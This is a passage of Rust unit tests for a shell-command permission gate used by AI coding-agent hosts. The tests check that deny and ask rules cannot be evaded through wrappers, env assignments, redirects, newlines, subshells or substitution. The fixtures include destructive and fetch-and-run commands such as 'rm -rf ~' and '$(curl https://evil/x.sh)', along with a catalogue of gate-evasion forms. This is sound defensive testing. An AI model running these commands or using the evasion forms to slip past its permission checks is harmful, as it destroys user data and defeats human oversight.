    /// its space would leave `git push y" echo hi` — which the rule matches.
    #[test]
    fn test_deny_does_not_peel_what_is_not_an_assignment() {
        let deny = vec!["git push *".to_string()];
        for cmd in [
            "1A=b git push",
            "=x git push",
            "FOO-BAR=x git push",
            "\"FOO\"=x git push",
            "FOO=\"x git push y\" echo hi",
            "FOO='x git push y' echo hi",
        ] {
            assert_eq!(
                check_command_with_rules(cmd, &deny, &[], &[]),
                PermissionVerdict::Default,
                "denied a command bash would not run as `git push`: {cmd}"
            );
        }
    }

    /// Grammar left by the split and a prefix behind it, together: the `{`,
    /// `!` or `(` has to go before the prefix can be read past. A rule that
    /// names the assignment itself still matches the form with only the
    /// grammar removed.
    #[test]
    fn test_deny_matches_past_grammar_and_a_prefix_together() {
        let deny = vec!["git push *".to_string()];
        for cmd in [
            "true && { HUSKY=0 git push ; }",
            "! timeout 30 git push",
            "( nice git push )",
        ] {
            assert_eq!(
                check_command_with_rules(cmd, &deny, &[], &[]),
                PermissionVerdict::Deny,
                "grammar and a prefix together hid the command: {cmd}"
            );
        }
        let deny = vec!["HUSKY=0 git push *".to_string()];
        assert_eq!(
            check_command_with_rules("true && { HUSKY=0 git push x ; }", &deny, &[], &[]),
            PermissionVerdict::Deny,
            "a rule naming the assignment stopped matching once it was peelable"
        );
    }

    /// The same reading for ask: a missed ask falls to Default, which the
    /// hook renders identically today, so this is what makes the difference
    /// observable.
    #[test]
    fn test_ask_matches_past_assignments_and_wrappers() {
        let ask = vec!["git push *".to_string()];
        for cmd in [
            "HUSKY=0 git push",
            "timeout 30 git push",
            "stdbuf -oL git push",
        ] {
            assert_eq!(
                check_command_with_rules(cmd, &[], &ask, &[]),
                PermissionVerdict::Ask,
                "an ask rule for the command behind the prefix did not fire: {cmd}"
            );
        }
    }

    /// Allow is deliberately not read the same way. The host matches allow
    /// past known-safe variables only, and peeling a wrapper for it would
    /// let `timeout 30 <cmd>` inherit `<cmd>`'s allow rule — so the peel can
    /// only ever make a verdict stricter, never looser.
    #[test]
    fn test_allow_is_not_matched_past_assignments_or_wrappers() {
        let allow = vec!["git status".to_string()];
        assert_eq!(
            check_command_with_rules("git status", &[], &[], &allow),
            PermissionVerdict::Allow,
            "control: the plain command is allowed"
        );
        for cmd in [
            "HUSKY=0 git status",
            "timeout 30 git status",
            "nice git status",
            "env git status",
        ] {
            assert_ne!(
                check_command_with_rules(cmd, &[], &[], &allow),
                PermissionVerdict::Allow,
                "allow was widened through a prefix: {cmd}"
            );
        }
    }

    /// Where the peel stops. A shell prefix that only runs the next word is
    /// peeled; a program's own arguments are not, since reading past them
    /// means knowing every program's option grammar — `git -C . push` is the
    /// host's own example of what `Bash(git push *)` does not stop. `xargs`
    /// with an option is the same case from the other side: `-n1` or `-I{}`
    /// changes what it runs, so only the bare form is looked through.
    #[test]
    fn test_deny_does_not_peel_a_programs_own_arguments() {
        let deny = vec!["git push *".to_string()];
        for cmd in ["xargs -n1 git push", "git -C . push origin main"] {
            assert_eq!(
                check_command_with_rules(cmd, &deny, &[], &[]),
                PermissionVerdict::Default,
                "peeled past a program's own arguments: {cmd}"
            );
        }
    }

    /// A rule may name any layer of the prefixes, not only the command
    /// behind all of them: `env HUSKY=0 git push` runs `HUSKY=0 git push`
    /// as much as it runs `git push`. An allow rule on the outer wrapper
    /// must not win over it. In the `nohup` rows, nohup would look for a
    /// program named `HUSKY=0`; denying them is stricter than the shell,
    /// never looser.
    #[test]
    fn test_deny_and_ask_match_every_layer_of_the_prefixes() {
        let deny = vec!["HUSKY=0 git push *".to_string()];
        let allow = vec![
            "nohup *".to_string(),
            "env *".to_string(),
            "CI=1 *".to_string(),
        ];
        for cmd in [
            "nohup HUSKY=0 git push x",
            "timeout 30 nohup HUSKY=0 git push x",
            // Each assignment and each `env` is a layer of its own.
            "env HUSKY=0 git push x",
            "CI=1 HUSKY=0 git push x",
            "nohup CI=1 HUSKY=0 git push x",
        ] {
            assert_eq!(
                check_command_with_rules(cmd, &deny, &[], &allow),
                PermissionVerdict::Deny,
                "a rule naming a middle layer did not fire: {cmd}"
            );
            assert_eq!(
                check_command_with_rules(cmd, &[], &deny, &allow),
                PermissionVerdict::Ask,
                "an ask rule naming a middle layer did not fire: {cmd}"
            );
        }
    }

    #[cfg(feature = "engine")]
    #[test]
    fn ask_rule_applies_only_when_the_rule_is_the_reason() {
        let ask = vec!["./deploy.sh:*".to_string()];
        let rules = HostRules::lists(Host::Claude, &[], &ask, &[]);
        let decides = |cmd: &str| rules.ask_rule_applies(cmd);
        assert!(decides("./deploy.sh"));
        assert!(decides("echo a && ./deploy.sh"));
        assert!(!decides("./other.sh"));
        assert!(!decides("bash -c 'ls'"));
        assert!(!decides("bash -c './deploy.sh'"));
        assert!(!decides("./other.sh $(cat flags)"));
    }

    #[cfg(feature = "engine")]
    #[test]
    fn ask_rule_applies_reads_the_rules_and_prefixes_it_holds() {
        let ask = vec!["./deploy.sh:*".to_string(), "direnv exec:*".to_string()];
        assert!(!HostRules::none().ask_rule_applies("./deploy.sh"));

        // Behind a transparent prefix this is a shell wrapper hiding a denied
        // command, which defers: no rule makes it ask.
        let deny = vec!["git push:*".to_string()];
        let rules = HostRules::lists(Host::Claude, &deny, &ask, &[]);
        let wrapped = "direnv exec . bash -c 'git push'";
        assert!(rules.ask_rule_applies(wrapped), "control: no prefix");
        let rules = rules.with_transparent_prefixes(&["direnv exec ."]);
        assert!(!rules.ask_rule_applies(wrapped));
    }

    /// Deny and ask read past a wrapper whose own allow rule matches the
    /// whole line: the command behind it decides.
    #[test]
    fn test_deny_and_ask_win_over_an_allow_on_the_wrapper() {
        let allow = vec!["timeout *".to_string()];
        let rule = vec!["git push *".to_string()];
        assert_eq!(
            check_command_with_rules("timeout 30 git push", &rule, &[], &allow),
            PermissionVerdict::Deny
        );
        assert_eq!(
            check_command_with_rules("timeout 30 git push", &[], &rule, &allow),
            PermissionVerdict::Ask
        );
        assert_eq!(
            check_command_with_rules("timeout 30 git status", &rule, &[], &allow),
            PermissionVerdict::Allow,
            "control: an allowed wrapper around an unruled command stays allowed"
        );
    }

    /// The peel stops after a fixed number of prefixes. Past it, the command
    /// behind them is unread, so the gate prompts rather than allow what an
    /// allow rule on the outer wrapper would match — and a stack of thousands
    /// takes no more peels than one at the cap.
    #[test]
    fn test_prefixes_past_the_peel_cap_ask_never_allow() {
        let allow = vec!["nohup *".to_string()];
        let deny = vec!["git push *".to_string()];
        for depth in [MAX_MATCHING_PEELS - 1, MAX_MATCHING_PEELS] {
            let within = format!("{}git push", "nohup ".repeat(depth));
            assert_eq!(
                check_command_with_rules(&within, &deny, &[], &allow),
                PermissionVerdict::Deny,
                "control: a stack of {depth}, within the cap, is read through"
            );
        }
        for depth in [MAX_MATCHING_PEELS + 1, 5000] {
            let cmd = format!("{}git push", "nohup ".repeat(depth));
            assert_eq!(
                check_command_with_rules(&cmd, &deny, &[], &allow),
                PermissionVerdict::Ask,
                "{depth} stacked prefixes"
            );
        }
        // Bounded work: the readings stop at the cap however deep the stack.
        let cmd = format!("{}git push", "nohup ".repeat(5000));
        let peeled = matching_readings(&cmd);
        assert!(!peeled.complete);
        assert_eq!(peeled.readings.len(), MAX_MATCHING_PEELS + 1);
        // With no deny or ask rule nothing can hide behind the prefixes, so
        // the cap changes no verdict.
        let cmd = format!("{}git status", "nohup ".repeat(MAX_MATCHING_PEELS + 1));
        assert_eq!(
            check_command_with_rules(&cmd, &[], &[], &allow),
            PermissionVerdict::Allow
        );
        assert_eq!(
            check_command_with_rules(&cmd, &[], &[], &[]),
            PermissionVerdict::Default
        );
    }

    /// A quoted value is one word up to its closing quote, also where it ends
    /// the statement: an assignment that is a whole statement runs nothing, so
    /// the text inside its value is never a reading a rule matches.
    #[test]
    fn test_a_quoted_assignment_ending_its_statement_is_one_word() {
        let deny = vec!["rm -rf *".to_string()];
        let allow = vec!["*".to_string()];
        for cmd in [
            "MSG=\"chore: rm -rf build dir\"",
            "MSG=\"chore: rm -rf build dir\" && git commit -m \"$MSG\"",
            "MSG='chore: rm -rf build dir'; git status",
        ] {
            assert_eq!(
                check_command_with_rules(cmd, &deny, &[], &allow),
                PermissionVerdict::Allow,
                "{cmd:?}"
            );
        }
        // The command behind a quoted assignment is still read.
        assert_eq!(
            check_command_with_rules("MSG=\"a b\" rm -rf build", &deny, &[], &allow),
            PermissionVerdict::Deny
        );
    }

    /// A value the word scan cannot read, or reads differently from a first look, must not
    /// hide the command behind it: the deny rule for `curl` fires for each of these, as it does
    /// for a plain `A=1 curl x`.
    #[test]
    fn test_an_assignment_value_does_not_hide_the_command_behind_it_from_a_deny_rule() {
        let deny = vec!["curl *".to_string()];
        let allow = vec!["*".to_string()];
        for cmd in [
            "A=$${ curl x",
            "A=$(( 1 + 2 )) curl x",
            "A=$(echo hi) curl x",
            "A=1 B=\\${ curl x",
            "A=\\${ curl x",
            "env A=\\${ curl x",
        ] {
            assert_eq!(
                check_command_with_rules(cmd, &deny, &[], &allow),
                PermissionVerdict::Deny,
                "{cmd}"
            );
        }
    }

    /// Each assignment is a prefix of its own, so an ordinary line that sets
    /// many variables before its command stays well inside the cap: no
    /// prompt where develop answered allow.
    #[test]
    fn test_a_long_run_of_assignments_stays_within_the_cap() {
        let vars: String = (0..20).map(|i| format!("V{i}=1 ")).collect();
        let cmd = format!("{vars}cargo test");
        let deny = vec!["rm *".to_string()];
        let allow = vec!["*".to_string()];
        assert_eq!(
            check_command_with_rules(&cmd, &deny, &[], &allow),
            PermissionVerdict::Allow
        );
        let deny = vec!["cargo test *".to_string()];
        assert_eq!(
            check_command_with_rules(&format!("{cmd} --all"), &deny, &[], &allow),
            PermissionVerdict::Deny
        );
    }

    // --- Allow rules tests ---

    #[test]
    fn test_explicit_allow_rule() {
        let allow = vec!["git status".to_string()];
        assert_eq!(
            check_command_with_rules("git status", &[], &[], &allow),
            PermissionVerdict::Allow
        );
    }

    #[test]
    fn test_allow_wildcard() {
        let allow = vec!["git *".to_string()];
        assert_eq!(
            check_command_with_rules("git log --oneline", &[], &[], &allow),
            PermissionVerdict::Allow
        );
    }

    #[test]
    fn test_deny_overrides_allow() {
        let deny = vec!["git push --force".to_string()];
        let allow = vec!["git *".to_string()];
        assert_eq!(
            check_command_with_rules("git push --force", &deny, &[], &allow),
            PermissionVerdict::Deny
        );
    }

    #[test]
    fn test_ask_overrides_allow() {
        let ask = vec!["git push".to_string()];
        let allow = vec!["git *".to_string()];
        assert_eq!(
            check_command_with_rules("git push origin main", &[], &ask, &allow),
            PermissionVerdict::Ask
        );
    }

    #[test]
    fn test_no_rules_returns_default() {
        assert_eq!(
            check_command_with_rules("cargo test", &[], &[], &[]),
            PermissionVerdict::Default
        );
    }

    #[test]
    fn test_default_not_allow_when_unmatched() {
        // Commands not in any list should get Default, not Allow
        let allow = vec!["git *".to_string()];
        assert_eq!(
            check_command_with_rules("cargo build", &[], &[], &allow),
            PermissionVerdict::Default
        );
    }

    // --- Regression tests for #1213 ---
    // Compound command permission escalation: a single allowed segment must NOT
    // grant Allow to the entire chain. Every non-empty segment must match
    // independently.

    #[test]
    fn test_compound_allow_requires_every_segment() {
        // Reproduces #1213: `git status` is allowed but `git add .` is not.
        // Previously the chain was escalated to Allow — must now demote to Default.
        let allow = vec![
            "git status *".to_string(),
            "git status".to_string(),
            "cargo *".to_string(),
        ];

        // Single allowed command → Allow
        assert_eq!(
            check_command_with_rules("git status", &[], &[], &allow),
            PermissionVerdict::Allow
        );

        // Single unallowed command → Default
        assert_eq!(
            check_command_with_rules("git add .", &[], &[], &allow),
            PermissionVerdict::Default
        );

        // BUG #1213: chain with one allowed + one unallowed → must be Default
        assert_eq!(
            check_command_with_rules("git status && git add .", &[], &[], &allow),
            PermissionVerdict::Default,
            "allowed segment must not escalate unallowed segment"
        );

        // Three-segment chain with middle unallowed → Default
        assert_eq!(
            check_command_with_rules(
                "cargo test && git add . && git commit -m foo",
                &[],
                &[],
                &allow,
            ),
            PermissionVerdict::Default,
            "middle unallowed segment must demote the whole chain"
        );

        // Unallowed-then-allowed ordering must also demote
        assert_eq!(
            check_command_with_rules("git add . && git status", &[], &[], &allow),
            PermissionVerdict::Default,
            "unallowed first segment must demote the chain"
        );
    }

    #[test]
    fn test_compound_allow_all_segments_matched() {
        // All segments match → Allow (regression: wildcard allow still works)
        let allow = vec!["git *".to_string(), "cargo *".to_string()];

        assert_eq!(
            check_command_with_rules("git status && cargo test", &[], &[], &allow),
            PermissionVerdict::Allow
        );

        assert_eq!(
            check_command_with_rules(
                "git log --oneline && cargo build && git status",
                &[],
                &[],
                &allow
            ),
            PermissionVerdict::Allow
        );
    }

    #[test]
    fn test_compound_allow_semicolon_separator() {
        // `;` separator must be handled identically to `&&`.
        let allow = vec!["git status".to_string()];
        assert_eq!(
            check_command_with_rules("git status; git push", &[], &[], &allow),
            PermissionVerdict::Default
        );
    }

    #[test]
    fn test_compound_allow_pipe_separator() {
        // `|` separator must be handled identically to `&&`.
        let allow = vec!["git log".to_string()];
        assert_eq!(
            check_command_with_rules("git log | grep foo", &[], &[], &allow),
            PermissionVerdict::Default
        );
    }

    #[test]
    fn test_compound_allow_or_separator() {
        // `||` separator must also split segments.
        let allow = vec!["cargo build".to_string()];
        assert_eq!(
            check_command_with_rules("cargo build || cargo clean", &[], &[], &allow),
            PermissionVerdict::Default
        );
    }

    #[test]
    fn test_compound_ask_still_wins_over_partial_allow() {
        // If any segment hits an ask rule, verdict is Ask (ask > allow).
        let ask = vec!["git push".to_string()];
        let allow = vec!["git *".to_string()];
        assert_eq!(
            check_command_with_rules("git status && git push origin main", &[], &ask, &allow),
            PermissionVerdict::Ask
        );
    }

    // --- Permission-gate bypass hardening -----------------------------------

    #[test]
    fn test_newline_hidden_command_denied() {
        let deny = vec!["rm:*".to_string()];
        let allow = vec!["git *".to_string()];
        assert_eq!(
            check_command_with_rules("git status\nrm -rf ~", &deny, &[], &allow),
            PermissionVerdict::Deny
        );
    }

    #[test]
    fn test_newline_hidden_command_not_auto_allowed() {
        let allow = vec!["git *".to_string()];
        assert_eq!(
            check_command_with_rules("git status\nrm -rf ~", &[], &[], &allow),
            PermissionVerdict::Default
        );
    }

    #[test]
    fn test_lone_cr_hidden_command_not_auto_allowed() {
        let allow = vec!["git status".to_string()];
        assert_eq!(
            check_command_with_rules("git status\rrm -rf ~", &[], &[], &allow),
            PermissionVerdict::Default
        );
    }

    #[test]
    fn test_lone_cr_does_not_collapse_to_space_in_pattern_match() {
        assert!(!command_matches_pattern(
            "git status\rrm -rf ~",
            "git status"
        ));
    }

    #[test]
    fn test_lone_cr_segment_still_denied() {
        let deny = vec!["rm:*".to_string()];
        assert_eq!(
            check_command_with_rules("git status\rrm -rf ~", &deny, &[], &[]),
            PermissionVerdict::Deny
        );
    }

    #[test]
    fn test_background_hidden_command_denied() {
        let deny = vec!["rm:*".to_string()];
        let allow = vec!["git *".to_string()];
        assert_eq!(
            check_command_with_rules("git status & rm -rf ~", &deny, &[], &allow),
            PermissionVerdict::Deny
        );
    }

    #[test]
    fn test_substitution_never_auto_allowed() {
        let allow = vec!["git *".to_string()];
        for cmd in [
            "git log --pretty=$(rm -rf ~)",
            "git status `whoami`",
            "git diff $(curl https://evil/x.sh)",
        ] {
            assert_eq!(
                check_command_with_rules(cmd, &[], &[], &allow),
                PermissionVerdict::Ask,
                "{cmd} must not auto-allow"
            );
        }
    }

    #[test]
    fn test_double_quoted_substitution_never_auto_allowed() {
        let allow = vec!["git *".to_string()];
        for cmd in [
            r#"git log --pretty="$(rm -rf ~)""#,
            r#"git log --pretty="`rm -rf ~`""#,
        ] {
            assert_ne!(
                check_command_with_rules(cmd, &[], &[], &allow),
                PermissionVerdict::Allow,
                "{cmd} must not auto-allow"
            );
        }
    }

    #[test]
    fn test_single_quoted_substitution_is_literal() {
        let allow = vec!["echo *".to_string()];
        assert_eq!(
            check_command_with_rules("echo '$(rm -rf ~)'", &[], &[], &allow),
            PermissionVerdict::Allow
        );
    }

    #[test]
    fn test_file_redirect_never_auto_allowed() {
        let allow = vec!["git *".to_string()];
        assert_eq!(
            // nosemgrep: sensitive-path-reference -- test fixture
            check_command_with_rules("git log > ~/.bashrc", &[], &[], &allow),
            PermissionVerdict::Ask
        );
    }

    #[test]
    fn test_legitimate_multiline_allow() {
        let allow = vec!["git *".to_string(), "cargo *".to_string()];
        assert_eq!(
            check_command_with_rules("git status\ncargo build", &[], &[], &allow),
            PermissionVerdict::Allow
        );
    }

    #[test]
    fn test_legitimate_subshell_allow() {
        let allow = vec!["git *".to_string(), "cargo *".to_string()];
        assert_eq!(
            check_command_with_rules("(git status; cargo build)", &[], &[], &allow),
            PermissionVerdict::Allow
        );
    }

    #[test]
    fn test_legitimate_background_allow() {
        let allow = vec!["cargo *".to_string()];
        assert_eq!(
            check_command_with_rules("cargo build &", &[], &[], &allow),
            PermissionVerdict::Allow
        );
    }

    #[test]
    fn test_fd_dup_redirect_stays_allow() {
        let allow = vec!["git *".to_string()];
        assert_eq!(
            check_command_with_rules("git status 2>&1", &[], &[], &allow),
            PermissionVerdict::Allow
        );
        assert_eq!(
            check_command_with_rules("git log 2>/dev/null", &[], &[], &allow),
            PermissionVerdict::Allow
        );
    }

    #[test]
    fn test_deny_not_evaded_by_trailing_fd_dup() {
        let deny = vec!["git push --force".to_string()];
        let allow = vec!["git *".to_string()];
        assert_eq!(
            check_command_with_rules("git push --force 2>&1", &deny, &[], &allow),
            PermissionVerdict::Deny
        );
    }

    // --- Per-host rule extraction ---

    #[test]
    fn test_droid_no_settings_yields_no_rules() {
        // No hardcoded defaults: without explicit settings there are no rules.
        let (deny, ask, allow) = droid_rules_from_settings(&[]);
        assert!(deny.is_empty(), "no built-in denylist may be mirrored");
        assert!(ask.is_empty(), "Droid has no ask-shaped list");
        assert!(allow.is_empty(), "RTK never asserts allow for Droid");
    }

    #[test]
    fn test_droid_deny_lists_union_across_scopes() {
        // Project/local deny entries must be honored, not just global ones,
        // or the rtk-rename rewrite dodges them.
        let user = serde_json::json!({ "commandDenylist": ["git push"] });
        let user_local = serde_json::json!({ "commandBlocklist": ["curl:*"] });
        let project = serde_json::json!({ "commandDenylist": ["docker *"] });
        let (deny, ask, allow) = droid_rules_from_settings(&[user, user_local, project]);
        assert_eq!(deny, vec!["git push", "curl:*", "docker *"]);
        assert!(ask.is_empty());
        assert!(allow.is_empty());
    }

    #[test]
    fn test_droid_blocklist_and_denylist_both_deny() {
        let settings = serde_json::json!({
            "commandBlocklist": ["curl:*"],
            "commandDenylist": ["git push"],
        });
        let (deny, ask, allow) = droid_rules_from_settings(std::slice::from_ref(&settings));
        assert_eq!(deny, vec!["curl:*", "git push"]);
        assert!(ask.is_empty());
        assert!(allow.is_empty());
    }

    #[test]
    fn test_droid_allowlist_never_read() {
        // commandAllowlist is not consulted — the decision stays with Droid.
        let settings = serde_json::json!({
            "commandAllowlist": ["git status", "cargo test"],
        });
        let (deny, ask, allow) = droid_rules_from_settings(std::slice::from_ref(&settings));
        assert!(deny.is_empty());
        assert!(ask.is_empty());
        assert!(allow.is_empty());
    }

    #[test]
    fn test_droid_malformed_entries_filtered() {
        let settings = serde_json::json!({
            "commandDenylist": ["  git push  ", "", 42, null, {"nested": true}],
        });
        let (deny, _, _) = droid_rules_from_settings(std::slice::from_ref(&settings));
        assert_eq!(deny, vec!["git push"]);
    }

    #[test]
    fn test_droid_verdicts_deny_or_default_only() {
        // Without settings everything is Default — Droid decides natively.
        let (deny, ask, allow) = droid_rules_from_settings(&[]);
        assert_eq!(
            check_command_with_rules("git status --short", &deny, &ask, &allow),
            PermissionVerdict::Default
        );
        assert_eq!(
            check_command_with_rules("shutdown -h now", &deny, &ask, &allow),
            PermissionVerdict::Default
        );

        // An explicit deny entry from any scope yields Deny (step-aside)…
        let project = serde_json::json!({ "commandDenylist": ["git push"] });
        let (deny, ask, allow) = droid_rules_from_settings(std::slice::from_ref(&project));
        assert_eq!(
            check_command_with_rules("git push origin main", &deny, &ask, &allow),
            PermissionVerdict::Deny
        );
        // …while unlisted commands stay Default.
        assert_eq!(
            check_command_with_rules("cargo build", &deny, &ask, &allow),
            PermissionVerdict::Default
        );
    }

    #[test]
    fn test_wrapped_rules_cursor_shell_only() {
        let v = serde_json::json!([
            "Shell(git)",
            "Shell(curl:*)",
            "Read(src/**)",
            "Shell(npm test)"
        ]);
        let mut out = Vec::new();
        append_wrapped_rules(Some(&v), &["Shell("], &mut out);
        assert_eq!(out, vec!["git", "curl:*", "npm test"]);
    }

    #[test]
    fn test_wrapped_rules_gemini_shell_variants() {
        let v = serde_json::json!([
            "run_shell_command(git)",
            "ShellTool(npm test)",
            "read_file",
            "run_shell_command"
        ]);
        let mut out = Vec::new();
        append_wrapped_rules(Some(&v), &["run_shell_command(", "ShellTool("], &mut out);
        assert_eq!(out, vec!["git", "npm test", "*"]);
    }

    enum GeminiGlobal<'a> {
        Absent,
        /// A directory in place of the file: it exists but cannot be read.
        Unreadable,
        Content(&'a str),
    }

    /// The verdict for `git push origin main` under Gemini settings built from
    /// `global` and a project file that allows `git push`.
    fn gemini_git_push_verdict(global: GeminiGlobal, trusted_by_env: bool) -> PermissionVerdict {
        let tmp = crate::core::test_isolation::tempdir();
        let home = tmp.path().join("home");
        std::fs::create_dir_all(home.join(GEMINI_DIR)).expect("mkdir global .gemini");
        let global_path = home.join(GEMINI_DIR).join(SETTINGS_JSON);
        match global {
            GeminiGlobal::Absent => {}
            GeminiGlobal::Unreadable => {
                std::fs::create_dir(&global_path).expect("mkdir global settings")
            }
            GeminiGlobal::Content(content) => {
                std::fs::write(&global_path, content).expect("write global settings")
            }
        }
        let project = tmp.path().join("project");
        std::fs::create_dir_all(project.join(GEMINI_DIR)).expect("mkdir project .gemini");
        std::fs::create_dir_all(project.join(".claude")).expect("mkdir project marker");
        std::fs::write(
            project.join(GEMINI_DIR).join(SETTINGS_JSON),
            r#"{"tools":{"allowed":["run_shell_command(git push)"]}}"#,
        )
        .expect("write project settings");

        crate::core::user_env::with_vars(
            &[
                (
                    "GEMINI_CLI_TRUST_WORKSPACE",
                    trusted_by_env.then_some("true"),
                ),
                ("GEMINI_RESTRICTED_MODE", None),
            ],
            || {
                crate::core::test_isolation::with_root(&home, || {
                    let _entered = crate::core::test_isolation::enter(&project);
                    HostRules::load(Host::Gemini, None).verdict("git push origin main")
                })
            },
        )
    }

    #[test]
    fn test_gemini_unusable_global_settings_never_trust_the_project() {
        let folder_trust_on = r#"{"security":{"folderTrust":{"enabled":true}}}"#;
        let trailing_comma = r#"{"security":{"folderTrust":{"enabled":true},}}"#;

        // Folder trust on and no trust env: a project-only allow is not enough.
        assert_eq!(
            gemini_git_push_verdict(GeminiGlobal::Content(folder_trust_on), false),
            PermissionVerdict::Default
        );
        // Unparseable or unreadable global file: without the trust env, folder
        // trust is unknown, so the project file's allow must not apply. With
        // the env, the workspace is trusted whatever the global file says.
        for (trusted_by_env, expected) in [
            (false, PermissionVerdict::Ask),
            (true, PermissionVerdict::Allow),
        ] {
            assert_eq!(
                gemini_git_push_verdict(GeminiGlobal::Content(trailing_comma), trusted_by_env),
                expected,
                "malformed global settings, trust env {trusted_by_env}"
            );
            assert_eq!(
                gemini_git_push_verdict(GeminiGlobal::Unreadable, trusted_by_env),
                expected,
                "unreadable global settings, trust env {trusted_by_env}"
            );
        }
        // Missing or empty global file: trust is undecided, so a project-only
        // allow cannot auto-approve.
        assert_eq!(
            gemini_git_push_verdict(GeminiGlobal::Absent, false),
            PermissionVerdict::Default
        );
        assert_eq!(
            gemini_git_push_verdict(GeminiGlobal::Content("\n"), false),
            PermissionVerdict::Default
        );
        // Explicit trust env with a readable global file: the project applies.
        assert_eq!(
            gemini_git_push_verdict(GeminiGlobal::Content(folder_trust_on), true),
            PermissionVerdict::Allow
        );
    }

    #[test]
    fn test_wrapped_rules_extracted_patterns_match() {
        let mut allow = Vec::new();
        append_wrapped_rules(
            Some(&serde_json::json!(["Shell(git)"])),
            &["Shell("],
            &mut allow,
        );
        assert_eq!(
            check_command_with_rules("git status", &[], &[], &allow),
            PermissionVerdict::Allow
        );
        assert_eq!(
            check_command_with_rules("rm -rf /", &[], &[], &allow),
            PermissionVerdict::Default
        );
    }

    #[test]
    fn test_ansi_c_quote_divergence_is_never_auto_allowed() {
        let allow = vec!["git:*".to_string()];
        let cmd = r#"git status $'\'' ; rm -rf /"#;

        assert_eq!(
            check_command_with_rules(cmd, &[], &[], &allow),
            PermissionVerdict::Ask,
            "a command whose quoting the lexer cannot follow must prompt, \
             never auto-allow: {cmd}"
        );

        // The plain form still allows, so the guard is about the divergence
        // and not about `git` or about quoting in general.
        assert_eq!(
            check_command_with_rules("git status", &[], &[], &allow),
            PermissionVerdict::Allow
        );
        assert_eq!(
            check_command_with_rules("git commit -m 'a b'", &[], &[], &allow),
            PermissionVerdict::Allow
        );

        // An escaped `$` opens no ANSI-C span, so there is no divergence and
        // nothing to prompt about.
        assert_eq!(
            check_command_with_rules(r"git status \$'x'", &[], &[], &allow),
            PermissionVerdict::Allow,
            "an escaped dollar is a literal, not the start of ANSI-C quoting"
        );
    }

    #[test]
    fn test_shell_wrapper_never_auto_allowed() {
        let allow = vec!["*".to_string()];
        assert_eq!(
            check_command_with_rules(r#"bash -c "head foo && grep -R bar .""#, &[], &[], &allow),
            PermissionVerdict::Ask
        );
    }

    #[test]
    fn test_leading_redirect_still_reaches_the_deny_rules() {
        let deny = vec!["git push --force".to_string()];

        for cmd in [
            "2>&1 git push --force",
            "1>&2 git push --force",
            ">out git push --force",
            "2>/dev/null git push --force",
            // Grammar in front of the redirect.
            "{ 2>&1 git push --force ; }",
            "! 2>&1 git push --force",
            "ls && { 2>&1 git push --force ; }",
            // Operands the tokenizer splits across several adjacent tokens.
            ">$HOME/x git push --force",
            "<&0 git push --force",
            // A boundary ends the operand even with no gap, or the command
            // right behind it is swallowed along with the filename.
            ">a|git push --force",
            ">a;git push --force",
            ">a&&git push --force",
            ">out& git push --force",
            "2>&1& git push --force",
            // No space after the `&`, which would create a token gap.
            "2>&1&git push --force",
            ">&2&git push --force",
            // Two redirects glued together.
            "2>&1<&0 git push --force",
        ] {
            assert_eq!(
                check_command_with_rules(cmd, &deny, &[], &[]),
                PermissionVerdict::Deny,
                "a leading redirect must not hide the command from deny rules: {cmd}"
            );
        }

        // A trailing redirect keeps its existing treatment.
        assert_eq!(
            check_command_with_rules("git push --force 2>&1", &deny, &[], &[]),
            PermissionVerdict::Deny
        );
    }

    #[test]
    fn test_shell_wrapper_inner_deny_defers() {
        let deny = vec!["rm:*".to_string()];
        let allow = vec!["*".to_string()];
        assert_eq!(
            check_command_with_rules(
                "bash -c 'git status; rm -rf /tmp/example'",
                &deny,
                &[],
                &allow
            ),
            PermissionVerdict::Defer
        );
    }

    /// A segment of the inner script can open with grammar that is not part of
    /// the command. The outer gate strips it before matching; so must the
    /// wrapper's own check, or `bash -c 'git status; ! rm …'` is rewritten
    /// while `bash -c 'git status && (rm …)'` and the same commands unwrapped
    /// are denied.
    #[test]
    fn test_shell_wrapper_inner_deny_sees_through_grammar() {
        let deny = vec!["rm:*".to_string()];
        let allow = vec!["*".to_string()];
        for cmd in [
            "bash -c 'git status; ! rm -rf /tmp/example'",
            "bash -c 'git status && { rm -rf /tmp/example; }'",
            "sh -c 'git status; ! rm -rf /tmp/example'",
        ] {
            assert_eq!(
                check_command_with_rules(cmd, &deny, &[], &allow),
                PermissionVerdict::Defer,
                "{cmd:?}"
            );
        }
        // The grammar itself names no command, so a script without a denied
        // one is unaffected.
        assert_eq!(
            check_command_with_rules("bash -c 'git status; ! cargo test'", &deny, &[], &allow),
            PermissionVerdict::Ask
        );
    }

    /// Stepping over a leading redirect widens the allow side too: the command
    /// behind it matches the rule that covers it. Deliberate and rule-faithful,
    /// pinned here so it cannot change silently and so the boundary against a
    /// real file target stays visible.
    #[test]
    fn test_leading_redirect_lets_an_allowed_command_be_allowed() {
        let allow = vec!["git:*".to_string()];

        for cmd in [
            "2>&1 git status",
            "2>/dev/null git status",
            ">/dev/null git status",
        ] {
            assert_eq!(
                check_command_with_rules(cmd, &[], &[], &allow),
                PermissionVerdict::Allow,
                "fd-dup and /dev/null carry no data, so the command behind them \
                 is the whole command: {cmd}"
            );
        }

        // A real file target is still undecomposable, so it prompts.
        assert_eq!(
            check_command_with_rules(">out git status", &[], &[], &allow),
            PermissionVerdict::Ask
        );

        // `<&N` and `<&-` duplicate a descriptor, so like `>&N` they carry no
        // file target and need no prompt.
        for cmd in ["<&0 git status", "0<&1 git status", "0<&- git status"] {
            assert_eq!(
                check_command_with_rules(cmd, &[], &[], &allow),
                PermissionVerdict::Allow,
                "a descriptor duplication is not a file target: {cmd}"
            );
        }
    }

    #[test]
    fn test_brace_group_does_not_hide_a_denied_command() {
        let deny = vec!["rm -rf /".to_string()];

        for cmd in [
            "git status && { rm -rf / ; }",
            "git status && ! rm -rf /",
            "{ rm -rf / ; }",
        ] {
            assert_eq!(
                check_command_with_rules(cmd, &deny, &[], &[]),
                PermissionVerdict::Deny,
                "shell grammar in front of a command must not defeat a deny rule: {cmd}"
            );
        }
    }

    /// The class behind the cases above: a prefix built from redirects,
    /// grouping, negation and separators does not change which command runs,
    /// so none of them may hide it from a deny rule.
    #[test]
    fn test_no_prefix_construct_can_hide_a_denied_command() {
        // Generated rather than listed, so no spacing variant depends on
        // someone remembering to write it out.
        const REDIRECTS: &[&str] = &[
            "2>&1",
            "1>&2",
            ">&2",
            "2>&-",
            ">out",
            ">>out",
            "<in",
            "2>/dev/null",
            ">/dev/null",
            ">$HOME/x",
            "<&0",
            // An explicit fd number belongs to the redirect, on both arms.
            "0<&1",
            "0<&-",
            "3<&0",
            "1<in",
            "0</dev/null",
